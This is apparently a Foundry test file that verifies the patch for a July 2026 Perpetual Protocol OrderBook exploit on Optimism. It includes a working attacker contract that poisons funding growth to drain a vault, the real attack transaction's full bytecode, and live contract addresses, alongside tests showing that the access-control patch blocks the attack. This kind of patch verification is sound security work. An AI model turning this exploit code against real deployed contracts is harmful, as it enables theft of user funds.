// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

// Patch verification for the Perpetual Protocol (Curie) OrderBook incident (Optimism, July 2026).
//
// The fix (patch/fix.diff): OrderBook.updateFundingGrowthAndLiquidityCoefficientInFundingPayment()
// starts with `_requireOnlyExchange()` (require(_msgSender() == _exchange, "OB_OEX")), as in
// Perpetual Protocol's own commit 44c5b5c. Both hit OrderBook implementations get the same patch.
// The patched runtimes in patch/runtime/<address>.hex are the patched source (patch/src/...)
// compiled with the on-chain contracts' exact compiler settings; they are built by
// crypto-training's scripts/build-poc-patch.mjs and are the code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-07-PerpetualProtocol_exp --match-path test/PerpetualProtocol_patch.sol -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IClearingHouseP {
    struct AddLiquidityParams {
        address baseToken;
        uint256 base;
        uint256 quote;
        int24 lowerTick;
        int24 upperTick;
        uint256 minBase;
        uint256 minQuote;
        bool useTakerBalance;
        uint256 deadline;
    }

    struct AddLiquidityResponse {
        uint256 base;
        uint256 quote;
        uint256 fee;
        uint256 liquidity;
    }

    function addLiquidity(AddLiquidityParams calldata params) external returns (AddLiquidityResponse memory);
    function settleAllFunding(address trader) external;
}

interface IOrderBookP {
    struct FundingGrowth {
        int256 twPremiumX96;
        int256 twPremiumDivBySqrtPriceX96;
    }

    function updateFundingGrowthAndLiquidityCoefficientInFundingPayment(
        address trader,
        address baseToken,
        FundingGrowth memory fundingGrowthGlobal
    ) external returns (int256);
    function getOpenOrderIds(address trader, address baseToken) external view returns (bytes32[] memory);
    function getExchange() external view returns (address);
}

interface IVaultP {
    function deposit(address token, uint256 amount) external;
    function withdraw(address token, uint256 amount) external;
    function getFreeCollateral(address trader) external view returns (uint256);
    function getClearingHouseConfig() external view returns (address);
}

interface IClearingHouseConfigP {
    function getSettlementTokenBalanceCap() external view returns (uint256);
}

IERC20P constant USDC = IERC20P(0x7F5c764cBc14f9669B88837ca1490cCa17c31607); // USDC.e (Optimism)

address constant CLEARINGHOUSE_1 = 0x4f7961ee13bDA96BFa9381B87D21b2Baed96F0b5;
address constant ORDERBOOK_1 = 0x772F48F073c1f328C264619fc3bbA28e3efdEfb0;
address constant VAULT_1 = 0x28bB48207C761eeD2A4aA9249083c429c719AaDB;
address constant VETH_1 = 0xab3F8a9599D62f09A71d7337dFfF4458a4C7fe27;

address constant CLEARINGHOUSE_2 = 0x8098c6273bD5F9D32d03E6cb62472a9E6608efF2;
address constant ORDERBOOK_2 = 0x4E26b6815d82BAa6B8c15Fe4ffB646dFb4b474c7;
address constant VAULT_2 = 0xf127fdb858F009938B4530aAC37E5Bc8e9a09C28;
address constant VETH_2 = 0x28D8a1a6BDEAF9d42dA6A55da8a34710e3434B97;

/// The per-market drain from test/2026-07-PerpetualProtocol.sol (dust order -> direct
/// poisoning call -> withdraw the whole vault), runnable against ONE market so market #2's
/// patch is exercised on its own.
contract OneMarketAttacker {
    function run(
        address clearingHouse,
        address orderBook,
        address vault,
        address baseToken,
        int24 lowerTick,
        int24 upperTick
    ) external {
        IClearingHouseP(clearingHouse).addLiquidity(
            IClearingHouseP.AddLiquidityParams({
                baseToken: baseToken,
                base: 2,
                quote: 1,
                lowerTick: lowerTick,
                upperTick: upperTick,
                minBase: 0,
                minQuote: 0,
                useTakerBalance: false,
                deadline: 1784221639
            })
        );
        IOrderBookP(orderBook).updateFundingGrowthAndLiquidityCoefficientInFundingPayment(
            address(this), baseToken, IOrderBookP.FundingGrowth({twPremiumX96: 10 ** 70, twPremiumDivBySqrtPriceX96: 0})
        );
        IVaultP(vault).withdraw(address(USDC), USDC.balanceOf(vault));
        USDC.transfer(msg.sender, USDC.balanceOf(address(this)));
    }
}

contract PerpetualProtocolPatchTest is Test {
    address constant ATTACKER = 0x957c6cF5E0F69597dB7A8065c94af1A48aBCA47d;
    uint256 constant ATTACK_BLOCK = 154311432;

    address constant ORDERBOOK_1_IMPL = 0xa0D9966de6dcb7982dC9a1bd7A6087f6F3eDD928;
    address constant ORDERBOOK_2_IMPL = 0x6bA44773CC1388605F57e7C3730f8Aff70773E5A;
    address constant EXCHANGE_1 = 0xcb5151d41845C63B002B262c4bD4b0dF76bD0B52;
    address constant EXCHANGE_2 = 0x0F9Fd1839c3792d6308Ca2a5D6CB0BF8DBB69ac8;
    string constant PATCHED_RUNTIME_1 = "patch/runtime/0xa0d9966de6dcb7982dc9a1bd7a6087f6f3edd928.hex";
    string constant PATCHED_RUNTIME_2 = "patch/runtime/0x6ba44773cc1388605f57e7c3730f8aff70773e5a.hex";

    // Exact creation bytecode (constructor + appended args) of the real incident tx, copied from
    // test/PerpetualProtocol_exp.sol.
    bytes constant ATTACK_INITCODE =
        hex"608060405234801561001057600080fd5b50604051610bfb380380610bfb83398101604081905261002f9161079e565b6001600160a01b0386166100"
        hex"5e5760405162461bcd60e51b815260040161005590610a5d565b60405180910390fd5b6001600160a01b0385166100845760405162461bcd60e51b81"
        hex"52600401610055906109fb565b818061008d5750805b6100a95760405162461bcd60e51b815260040161005590610a32565b81156100bb576100bb60"
        hex"018686610257565b80156100cd576100cd60028685610257565b6040516370a0823160e01b81526000906001600160a01b038716906370a082319061"
        hex"00fc903090600401610967565b60206040518083038186803b15801561011457600080fd5b505afa158015610128573d6000803e3d6000fd5b505050"
        hex"506040513d601f19601f8201168201806040525081019061014c9190610856565b90506000811161016e5760405162461bcd60e51b81526004016100"
        hex"5590610a85565b60405163a9059cbb60e01b81526001600160a01b0387169063a9059cbb9061019c908a9085906004016109ab565b60206040518083"
        hex"0381600087803b1580156101b657600080fd5b505af11580156101ca573d6000803e3d6000fd5b505050506040513d601f19601f8201168201806040"
        hex"52508101906101ee919061081b565b61020a5760405162461bcd60e51b815260040161005590610ad6565b866001600160a01b03167f0127cdda570a"
        hex"7a40fa3bb7f139ea95a4bbfbbb21f3edb17494dec6f1fe25fe53826040516102439190610b7f565b60405180910390a250505050505050610bae565b"
        hex"60008061026a8360046020020151610584565b9092509050600083600160200201516001600160a01b031663c35eb28c604051806101200160405280"
        hex"876003600581106102a057fe5b60200201516001600160a01b0316815260200160028152602001600181526020018660020b81526020018560020b81"
        hex"526020016000815260200160008152602001600015158152602001428152506040518263ffffffff1660e01b815260040161030a9190610afc565b60"
        hex"8060405180830381600087803b15801561032457600080fd5b505af1158015610338573d6000803e3d6000fd5b505050506040513d601f19601f8201"
        hex"168201806040525081019061035c919061086e565b6040808601516060870151825180840184527d0172ebad6ddc73c86d67c5faa71c245689c10795"
        hex"024000000000000000008152600060208201529251633fe1339b60e11b81529394506001600160a01b0390911692637fc26736926103c89230929091"
        hex"9060040161097b565b602060405180830381600087803b1580156103e257600080fd5b505af11580156103f6573d6000803e3d6000fd5b5050505060"
        hex"40513d601f19601f8201168201806040525081019061041a9190610856565b5083516040516370a0823160e01b81526000916001600160a01b038816"
        hex"916370a082319161044a91600401610967565b60206040518083038186803b15801561046257600080fd5b505afa158015610476573d6000803e3d60"
        hex"00fd5b505050506040513d601f19601f8201168201806040525081019061049a9190610856565b9050600081116104bc5760405162461bcd60e51b81"
        hex"5260040161005590610aaa565b845160405163f3fef3a360e01b81526001600160a01b039091169063f3fef3a3906104ed90899085906004016109ab"
        hex"565b600060405180830381600087803b15801561050757600080fd5b505af115801561051b573d6000803e3d6000fd5b505050508460006005811061"
        hex"052c57fe5b60200201516001600160a01b03168760ff167f4300e6300c60a81ab344f38d368c4947d34c46e23ab7de24322d681fa845255c83856060"
        hex"0151604051610573929190610b88565b60405180910390a350505050505050565b6000806000836001600160a01b0316633850c7bd6040518163ffff"
        hex"ffff1660e01b815260040160e06040518083038186803b1580156105c257600080fd5b505afa1580156105d6573d6000803e3d6000fd5b5050505060"
        hex"40513d601f19601f820116820180604052508101906105fa91906108cc565b50505050509150506000846001600160a01b031663d0c93a7c60405181"
        hex"63ffffffff1660e01b815260040160206040518083038186803b15801561063d57600080fd5b505afa158015610651573d6000803e3d6000fd5b5050"
        hex"50506040513d601f19601f82011682018060405250810190610675919061083c565b905060008160020b1361069a5760405162461bcd60e51b815260"
        hex"0401610055906109c4565b60008160020b8360020b816106ab57fe5b078303905060008360020b1280156106d457508160020b8360020b816106cd57"
        hex"fe5b0760020b15155b156106dd578190035b81019560029091028601945092505050565b600082601f8301126106ff578081fd5b60405160a0810160"
        hex"01600160401b038111828210171561071b57fe5b604052808360a0810186101561072f578384fd5b835b600581101561075a57815161074581610b96"
        hex"565b83526020928301929190910190600101610731565b509195945050505050565b8051801515811461077557600080fd5b919050565b8051600281"
        hex"900b811461077557600080fd5b805161ffff8116811461077557600080fd5b6000806000806000806101c087890312156107b7578182fd5b86516107"
        hex"c281610b96565b60208801519096506107d381610b96565b94506107e288604089016106ef565b93506107f18860e089016106ef565b925061080061"
        hex"01808801610765565b915061080f6101a08801610765565b90509295509295509295565b60006020828403121561082c578081fd5b61083582610765"
        hex"565b9392505050565b60006020828403121561084d578081fd5b6108358261077a565b600060208284031215610867578081fd5b5051919050565b60"
        hex"006080828403121561087f578081fd5b604051608081016001600160401b038111828210171561089b57fe5b80604052508251815260208301516020"
        hex"82015260408301516040820152606083015160608201528091505092915050565b600080600080600080600060e0888a0312156108e6578081fd5b87"
        hex"516108f181610b96565b96506108ff6020890161077a565b955061090d6040890161078c565b945061091b6060890161078c565b9350610929608089"
        hex"0161078c565b925060a088015160ff8116811461093e578182fd5b915061094c60c08901610765565b905092959891949750929550565b1515905256"
        hex"5b60020b9052565b6001600160a01b0391909116815260200190565b6001600160a01b03938416815291909216602080830191909152825160408301"
        hex"5290910151606082015260800190565b6001600160a01b03929092168252602082015260400190565b60208082526014908201527f696e76616c6964"
        hex"207469636b2073706163696e67000000000000000000000000604082015260600190565b60208082526015908201527f7a65726f20736574746c656d"
        hex"656e7420746f6b656e0000000000000000000000604082015260600190565b6020808252601190820152701b9bc81d185c99d95d08195b98589b1959"
        hex"607a1b604082015260600190565b6020808252600e908201526d1e995c9bc81c9958da5c1a595b9d60921b604082015260600190565b602080825260"
        hex"0b908201526a6e6f2070726f636565647360a81b604082015260600190565b602080825260129082015271195b5c1d1e481d185c99d95d081d985d5b"
        hex"1d60721b604082015260600190565b6020808252600c908201526b1cddd9595c0819985a5b195960a21b604082015260600190565b81516001600160"
        hex"a01b031681526020808301519082015260408083015190820152606080830151610120830191610b3590840182610960565b506080830151610b4860"
        hex"80840182610960565b5060a083015160a083015260c083015160c083015260e0830151610b6f60e084018261095a565b506101009283015191909201"
        hex"5290565b90815260200190565b918252602082015260400190565b6001600160a01b0381168114610bab57600080fd5b50565b603f80610bbc600039"
        hex"6000f3fe6080604052600080fdfea26469706673582212208283c3dfba8859ad81cd4c83bf40f4c0cda00afbc237a06a222c71fd003a676a64736f6c"
        hex"63430007060033000000000000000000000000957c6cf5e0f69597db7a8065c94af1a48abca47d0000000000000000000000007f5c764cbc14f9669b"
        hex"88837ca1490cca17c3160700000000000000000000000028bb48207c761eed2a4aa9249083c429c719aadb0000000000000000000000004f7961ee13"
        hex"bda96bfa9381b87d21b2baed96f0b5000000000000000000000000772f48f073c1f328c264619fc3bba28e3efdefb0000000000000000000000000ab"
        hex"3f8a9599d62f09a71d7337dfff4458a4c7fe2700000000000000000000000066b0c7c9d7678b46a935fbc42005f25a48807a98000000000000000000"
        hex"000000f127fdb858f009938b4530aac37e5bc8e9a09c280000000000000000000000008098c6273bd5f9d32d03e6cb62472a9e6608eff20000000000"
        hex"000000000000004e26b6815d82baa6b8c15fe4ffb646dfb4b474c700000000000000000000000028d8a1a6bdeaf9d42da6a55da8a34710e3434b9700"
        hex"0000000000000000000000059cfe14eb65a9e7d280336e4376910f9ed218410000000000000000000000000000000000000000000000000000000000"
        hex"0000010000000000000000000000000000000000000000000000000000000000000001";

    function setUp() public {
        // Same fork as test/PerpetualProtocol_exp.sol: one block before the attack.
        vm.createSelectFork("http://127.0.0.1:8550", ATTACK_BLOCK - 1);
        vm.label(VAULT_1, "Vault#1");
        vm.label(VAULT_2, "Vault#2");
        vm.label(ORDERBOOK_1, "OrderBook#1");
        vm.label(ORDERBOOK_2, "OrderBook#2");
        vm.label(address(USDC), "USDC.e");

        // anvil_state.json only holds the storage the original attack touched, and the
        // vulnerable code never reads OrderBook's `_exchange` (slot 205 = 0xcd), so it is missing
        // from the snapshot and reads as 0. Restore the on-chain values (eth_getStorageAt at block
        // 154311431 on Optimism): each OrderBook's `_exchange` is its market's Exchange proxy.
        vm.store(ORDERBOOK_1, bytes32(uint256(205)), bytes32(uint256(uint160(EXCHANGE_1))));
        vm.store(ORDERBOOK_2, bytes32(uint256(205)), bytes32(uint256(uint160(EXCHANGE_2))));
    }

    function _applyPatch() internal {
        vm.etch(ORDERBOOK_1_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME_1))));
        vm.etch(ORDERBOOK_2_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME_2))));
    }

    /// Deploys the exact creation bytecode of the real incident tx (the whole attack runs in
    /// its constructor) and bubbles up the constructor's revert data if it reverts.
    function deployRealAttack() external returns (address deployed) {
        bytes memory code = ATTACK_INITCODE;
        assembly {
            deployed := create(0, add(code, 0x20), mload(code))
            if iszero(deployed) {
                returndatacopy(0, 0, returndatasize())
                revert(0, returndatasize())
            }
        }
    }

    /// Control: on the original code the real attack drains both vaults.
    function test_vulnerable_vaultsDrained() public {
        uint256 v1 = USDC.balanceOf(VAULT_1);
        uint256 v2 = USDC.balanceOf(VAULT_2);
        uint256 eoa = USDC.balanceOf(ATTACKER);
        this.deployRealAttack();
        emit log_named_decimal_uint("vulnerable: attacker EOA gain", USDC.balanceOf(ATTACKER) - eoa, 6);
        emit log_named_decimal_uint("vulnerable: vault#1 lost", v1 - USDC.balanceOf(VAULT_1), 6);
        emit log_named_decimal_uint("vulnerable: vault#2 lost", v2 - USDC.balanceOf(VAULT_2), 6);
        assertEq(USDC.balanceOf(VAULT_1), 0, "vault#1 drained");
        assertEq(USDC.balanceOf(VAULT_2), 0, "vault#2 drained");
        assertEq(USDC.balanceOf(ATTACKER) - eoa, 3_062_213_107, "attacker gains 3,062.213107 USDC.e");
    }

    /// The same real attack against the patched OrderBooks reverts with OB_OEX; nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 v1 = USDC.balanceOf(VAULT_1);
        uint256 v2 = USDC.balanceOf(VAULT_2);
        uint256 eoa = USDC.balanceOf(ATTACKER);

        vm.expectRevert(bytes("OB_OEX"));
        this.deployRealAttack();

        emit log_named_decimal_uint("patched: vault#1 balance", USDC.balanceOf(VAULT_1), 6);
        emit log_named_decimal_uint("patched: vault#2 balance", USDC.balanceOf(VAULT_2), 6);
        assertEq(USDC.balanceOf(VAULT_1), v1, "vault#1 keeps its USDC.e");
        assertEq(USDC.balanceOf(VAULT_2), v2, "vault#2 keeps its USDC.e");
        assertEq(USDC.balanceOf(ATTACKER), eoa, "attacker gains nothing");
    }

    /// Market #2's patch on its own: the per-market attack against the second deployment reverts.
    function test_patched_market2AttackBlocked() public {
        _applyPatch();
        uint256 v2 = USDC.balanceOf(VAULT_2);
        OneMarketAttacker a = new OneMarketAttacker();
        vm.expectRevert(bytes("OB_OEX"));
        a.run(CLEARINGHOUSE_2, ORDERBOOK_2, VAULT_2, VETH_2, 83400, 83520);
        assertEq(USDC.balanceOf(VAULT_2), v2, "vault#2 keeps its USDC.e");
    }

    /// The guard admits the market's own Exchange and nobody else.
    function test_patched_onlyExchangeCanUpdateFunding() public {
        _applyPatch();
        IOrderBookP.FundingGrowth memory g = IOrderBookP.FundingGrowth({twPremiumX96: 0, twPremiumDivBySqrtPriceX96: 0});

        vm.prank(makeAddr("stranger"));
        vm.expectRevert(bytes("OB_OEX"));
        IOrderBookP(ORDERBOOK_1).updateFundingGrowthAndLiquidityCoefficientInFundingPayment(address(1), VETH_1, g);

        assertEq(IOrderBookP(ORDERBOOK_1).getExchange(), EXCHANGE_1);
        vm.prank(EXCHANGE_1);
        int256 coeff =
            IOrderBookP(ORDERBOOK_1).updateFundingGrowthAndLiquidityCoefficientInFundingPayment(address(1), VETH_1, g);
        assertEq(coeff, 0, "Exchange call goes through (no orders for this trader)");
    }

    /// Honest maker flow on the patched market: deposit, add liquidity (Exchange settles funding
    /// through the guarded function), settle funding again, withdraw.
    function test_patched_makerFlowStillWorks() public {
        _applyPatch();
        // At this block market #1's settlement-token balance cap is 0 (new deposits closed), so
        // lift the cap for this test only; nothing else is mocked.
        address cfg = IVaultP(VAULT_1).getClearingHouseConfig();
        vm.mockCall(
            cfg, abi.encodeCall(IClearingHouseConfigP.getSettlementTokenBalanceCap, ()), abi.encode(type(uint256).max)
        );
        address alice = makeAddr("alice");
        deal(address(USDC), alice, 1_000e6);
        uint256 vaultBefore = USDC.balanceOf(VAULT_1);

        vm.startPrank(alice);
        USDC.approve(VAULT_1, type(uint256).max);
        IVaultP(VAULT_1).deposit(address(USDC), 1_000e6);
        IClearingHouseP(CLEARINGHOUSE_1).addLiquidity(
            IClearingHouseP.AddLiquidityParams({
                baseToken: VETH_1,
                base: 2,
                quote: 1,
                lowerTick: 84120,
                upperTick: 84240,
                minBase: 0,
                minQuote: 0,
                useTakerBalance: false,
                deadline: block.timestamp + 1 hours
            })
        );
        assertEq(IOrderBookP(ORDERBOOK_1).getOpenOrderIds(alice, VETH_1).length, 1, "alice's order is open");

        vm.warp(block.timestamp + 1 hours);
        IClearingHouseP(CLEARINGHOUSE_1).settleAllFunding(alice);
        uint256 free = IVaultP(VAULT_1).getFreeCollateral(alice);
        emit log_named_decimal_uint("patched: alice free collateral after settlement", free, 6);
        assertLe(free, 1_000e6, "free collateral is her own deposit, no inflated PnL");

        IVaultP(VAULT_1).withdraw(address(USDC), 500e6);
        vm.stopPrank();

        assertEq(USDC.balanceOf(alice), 500e6, "alice withdrew 500 USDC.e");
        assertEq(USDC.balanceOf(VAULT_1), vaultBefore + 500e6, "vault holds the rest of her deposit");
    }
}
